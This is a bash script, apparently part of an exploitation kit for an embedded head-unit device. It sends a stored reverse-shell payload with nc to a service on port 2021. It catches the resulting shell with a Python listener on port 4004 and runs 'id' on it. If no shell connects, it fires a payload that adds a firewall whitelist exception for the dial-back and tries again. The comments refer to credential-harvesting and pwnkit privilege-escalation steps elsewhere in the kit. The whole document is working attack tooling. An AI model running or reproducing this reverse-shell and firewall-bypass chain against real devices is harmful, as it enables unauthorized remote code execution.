#!/bin/bash
# open-dialback.sh — ensure the HU->Pi:4004 dial-back is OPEN via the GCF whitelist.
# Marker test: fire the reverse-shell on :2021; if a shell dials back, the dial-back is already open.
# If SILENT, fire the whitelist-dialback exception and re-test. Leaves NO persistent state.
# ~1-3 :2021 fires. (The proven GCF dial-back: window sections 1-2, minus the harvest rider + pwnkit step.)
set -u
KIT="$(cd "$(dirname "$0")/.." && pwd)"; . "$KIT/config.sh"

marker(){  # 0 if a shell dials :4004 within 12s of firing the reverse-shell
  sudo fuser -k "${PORT}/tcp" >/dev/null 2>&1; sleep 1
  ( PPORT="$PORT" python3 -I - <<'PY'
import socket,os,sys,time
port=int(os.environ.get("PPORT","4004"))
s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
s.bind(("0.0.0.0",port)); s.listen(1); s.settimeout(12)
try: c,a=s.accept()
except Exception: sys.exit(1)
time.sleep(0.4); c.sendall(b"id\n"); time.sleep(1.2)
c.settimeout(2); b=b""
try:
    while True:
        d=c.recv(4096)
        if not d: break
        b+=d
except Exception: pass
print("  marker id:", b.decode("utf-8","replace").strip()[-80:]); c.close(); s.close()
sys.exit(0 if b"uid=" in b else 2)
PY
  ) & P=$!
  # poll until the marker listener is actually up on :$PORT (no blind sleep)
  for i in $(seq 1 40); do ss -ltn 2>/dev/null | grep -q ":$PORT " && break; sleep 0.25; done
  timeout 5 nc "$HU" "$GCF_PORT" < "$PAYLOADS/reverse-shell.nonl" >/dev/null 2>&1
  wait "$P"
}

# free :2021 reachability gate
timeout 3 bash -c "echo > /dev/tcp/$HU/$GCF_PORT" 2>/dev/null || { echo ":2021 not reachable — run ncm/arp-recover.sh first"; exit 1; }

echo "marker #1 — is the dial-back already open?"
if marker; then echo "DIAL-BACK OPEN (marker returned a shell)"; exit 0; fi

echo "marker SILENT -> firing whitelist-dialback exception (NWS_PF_setException out :$PORT)"
sudo ss -K dst "$HU" dport = "$GCF_PORT" 2>/dev/null; sleep 1
timeout 5 nc "$HU" "$GCF_PORT" < "$PAYLOADS/whitelist-dialback.nonl" >/dev/null 2>&1
sleep 1

echo "marker #2 — after whitelist"
if marker; then echo "DIAL-BACK OPEN after whitelist"; exit 0; fi

echo "STILL SILENT — dial-back not opening. Try $PAYLOADS/whitelist-inbound.nonl, or triage :2021 (do NOT keep firing)."
exit 1
